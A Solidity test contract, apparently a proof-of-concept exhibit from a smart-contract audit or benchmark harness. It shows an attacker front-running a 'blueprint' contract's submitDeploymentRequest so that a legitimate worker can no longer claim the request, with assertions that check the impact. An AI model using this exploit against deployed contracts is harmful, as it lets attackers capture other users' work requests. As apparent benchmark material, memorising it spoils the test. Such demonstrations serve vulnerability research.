// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L01_r1 is ExhibitHarness {
    address internal constant USER = address(0xBEEF);
    address internal constant WORKER_A = address(0x1001);
    address internal constant WORKER_B = address(0x1002);
    address internal constant ATTACKER = address(0xA77A);

    bytes32 internal constant PROJECT_1 = keccak256("project-1");
    bytes32 internal constant PROJECT_2 = keccak256("project-2");

    function _createRequest(bytes32 pid, address user) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createProjectIDAndDeploymentRequest(
            pid,
            "eyJ0eXBlIjoiREEifQ==",
            "https://server.example"
        );
    }

    function _claimData(bytes32 pid, bytes32 reqId) private pure returns (bytes memory) {
        return abi.encodeWithSelector(
            bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)")),
            pid,
            reqId
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 req1 = _createRequest(PROJECT_1, USER);
        bytes32 req2 = _createRequest(PROJECT_2, USER);

        // Legitimate worker successfully claims the first request.
        vm.startPrank(WORKER_A);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), _claimData(PROJECT_1, req1));
        vm.stopPrank();
        assertTrue(okBefore, "legitimate claim before attack failed");

        // Attacker front-runs the second request and captures it.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(PROJECT_2, req2);

        // A fresh legitimate worker can no longer claim the captured request.
        vm.startPrank(WORKER_B);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), _claimData(PROJECT_2, req2));
        vm.stopPrank();
        assertFalse(okAfter, "legitimate claim after attack unexpectedly succeeded");
    }
}
